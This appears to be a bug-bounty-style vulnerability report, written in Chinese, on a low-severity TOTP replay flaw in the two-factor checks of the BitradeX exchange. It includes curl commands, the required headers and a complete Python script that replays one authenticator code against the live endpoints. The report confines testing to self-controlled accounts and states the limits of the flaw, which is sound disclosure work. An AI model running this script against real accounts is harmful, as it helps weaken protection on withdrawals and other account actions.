# BitradeX FA googleCode 无防重放（同一 TOTP 码重复铸 faResultId）

目标：https://app.bitradex.mobi（app.bitradex.ai / www.bitradex.ai 同一后端）
接口：GET /v1/user/fa/getFaCheckItem、GET /v1/user/fa/getFaResult
结论：googleCode 只做值比对，无「已用」标记、不绑 faCheckId；同一 6 位码在有效窗口内可反复换取新的 faResultId（含换 faCheckId）。faResultId 本身是一次性且强绑 faBizType，故影响限于「一码授权多个连续动作」。

## 0. 前置与头

- 一条未过期 Bearer accessToken（自控账号，零余额更安全）
- 该账号 GA base32 种子（仅自控账号测试用）
- 直连，不走代理：curl.exe --noproxy '*'（本机 Python: ProxyHandler({}) / trust_env=False）
- 头：Authorization: Bearer <tok>、token: <tok>、check_agent: app_traffic、device: app、lang: en、iPhone UA
- 不要带 user-id / account-id（网关直接 499）

## 1. 取 faCheckId（确认该 biz 用的是 GA 因子）

    curl -sS -k --noproxy '*' \
      -H "Authorization: Bearer $TOK" -H "token: $TOK" \
      -H 'check_agent: app_traffic' -H 'device: app' -H 'lang: en' \
      -H 'User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148' \
      'https://app.bitradex.mobi/v1/user/fa/getFaCheckItem?faBizType=101'

判定：code:0；data.faCheckId 有值；data.faItems 含 {"validateItemType":2,"priority":1}（=GA）。
若 faItems 是 validateItemType:0(EMAIL) / 1(SMS) 或为空，本漏洞点不适用。

## 2. 首次校验（正样本）

    curl -sS -k --noproxy '*' [同上头] \
      'https://app.bitradex.mobi/v1/user/fa/getFaResult?faCheckId=<chk>&faBizType=101&googleCode=<6位TOTP>'

→ code:0，data.faResultId = F1

## 3. 重放同一码（核心判据）

(a) 同一 faCheckId + 同一码，立即再提交
    → 仍 code:0，且返回**新的** faResultId（不是 F1）⇒ 码未被消费

(b) GET getFaCheckItem 取新 faCheckId，再提交**同一码**
    → 仍 code:0 ⇒ 码不绑定 faCheckId

(c) 若提交 totp(-3)/乱码 → 1304（真正的负样本）
    若提交 totp(-1)（30s 前）→ 仍 code:0 ⇒ 服务端容差 ±1 步，
    不要把 t-1 的通过当作「码有效」的证据。

## 4. faResultId 侧的边界（为什么严重度是 low）

- F1 用于另一个 faBizType（如 102 建提现地址）→ {"code":1,"msg":"当前操作凭证无法操作当前流程"}
- F1 发 withdraw（3 USDT / 零余额）→ 通过 fa 门，停在 {"msg":"WITHDRAW_011"}（余额门）
- 同一 F1 再发同一单 → {"code":1,"msg":"当前操作已超时请重新开始您的流程"}
  （与随机伪造 faResultId 的回显完全一致）⇒ faResultId 一次性、且绑 faBizType。

因此真实可利用面是：**一个 6 位码 + 若干次 getFaCheckItem，可连续铸造多个一次性凭证**，覆盖同一 biz 内的多个连续动作；不能跨 biz、不能无限用同一个 faResultId。

## 5. 复现脚本（sanitized，可直接改常量运行）

```python
# -*- coding: utf-8 -*-
"""BitradeX FA googleCode 无防重放验证：同一 TOTP 码重复铸 faResultId。
用法：填 BASE/TOK/SEED/BIZ 后 python fa_code_replay.py
注意：SEED 必须是自控账号的 GA 种子；不要对未授权账号使用。"""
import base64, hashlib, hmac, json, struct, subprocess, time

BASE = "https://app.bitradex.mobi"      # app.bitradex.ai 同后端
TOK  = "<ACCESS_TOKEN>"                 # Bearer token
SEED = "<GA_SEED_BASE32>"               # 自控账号 GA 种子
BIZ  = 101                              # faBizType：101 提现 / 102 加地址 / 104 置白 ...

UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) "
      "AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148")


def hotp(seed, counter):
    key = base64.b32decode(seed.upper() + "=" * ((8 - len(seed) % 8) % 8))
    d = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
    o = d[-1] & 0x0F
    return str((struct.unpack(">I", d[o:o + 4])[0] & 0x7FFFFFFF) % 1000000).zfill(6)


def totp(off=0):
    return hotp(SEED, int(time.time() // 30) + off)


def call(method, path, body=None, extra=None):
    cmd = ["curl.exe", "-sS", "-k", "--noproxy", "*", "-m", "30", "-X", method, BASE + path,
           "-H", "Authorization: Bearer " + TOK, "-H", "token: " + TOK,
           "-H", "check_agent: app_traffic", "-H", "device: app", "-H", "lang: en",
           "-H", "User-Agent: " + UA, "-w", "\n__HTTP=%{http_code}"]
    if body is not None:
        cmd += ["-H", "Content-Type: application/json", "-d", json.dumps(body)]
    for h in (extra or []):
        cmd += ["-H", h]
    p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace")
    out = (p.stdout or "") + (p.stderr or "")
    body_txt, _, st = out.rpartition("__HTTP=")
    return st.strip().splitlines()[0] if st.strip() else None, body_txt.strip()


def jget(chk, code, biz=BIZ):
    st, b = call("GET", "/v1/user/fa/getFaResult?faCheckId=%s&faBizType=%d&googleCode=%s" % (chk, biz, code))
    j = json.loads(b) if b.startswith("{") else {}
    return st, b, (j.get("data") or {}).get("faResultId")


def new_chk(biz=BIZ):
    st, b = call("GET", "/v1/user/fa/getFaCheckItem?faBizType=%d" % biz)
    j = json.loads(b) if b.startswith("{") else {}
    d = j.get("data") or {}
    print("checkitem", st, "faCheckId=", d.get("faCheckId"), "faItems=", d.get("faItems"))
    return d.get("faCheckId")


if __name__ == "__main__":
    code = totp(0)
    print("code", code)
    chk1 = new_chk()
    print("A  first use  :", jget(chk1, code))
    time.sleep(1.5)
    print("B  same chk+code:", jget(chk1, code))          # 期望：新的 faResultId
    chk2 = new_chk()
    time.sleep(1.2)
    print("C  new chk+code :", jget(chk2, code))          # 期望：仍 code:0
    print("D  t-1 window   :", jget(chk2, totp(-1)))      # 期望 code:0 => ±1 步容差
    print("E  t-3 window   :", jget(chk2, totp(-3)))      # 期望 1304
```

## 6. 失败原因对照

| 现象 | 含义 |
|---|---|
| code:1304 | googleCode 值不对，或该 faBizType 的 faItems 里没有 validateItemType:2 |
| code:1306 | 手里的种子不是当前生效种子（getGoogleSecret 可能只回待绑定新种子） |
| code:499 | 请求带了 user-id / account-id 头，被网关拦 |
| 空回显 / 超时 | 走了本机代理，需 --noproxy '*' |
| faResultId 使用时报「当前操作凭证无法操作当前流程」 | biz 不匹配（faResultId 与 faBizType 强绑定） |
| faResultId 使用时报「当前操作已超时请重新开始您的流程」 | faResultId 已被消费过一次（一次性） |

## 7. 未验证 / 勿外推

- SMS（validateItemType=1）与 EMAIL（validateItemType=0）因子的同型重放**未实测**。若它们与 GA 共用同一校验实现，则「一次码驱动多步」也成立；目前只是推测。
- 本结论不改变 faResultId 的一次性语义，不能据此宣称「2FA 可完全绕过」。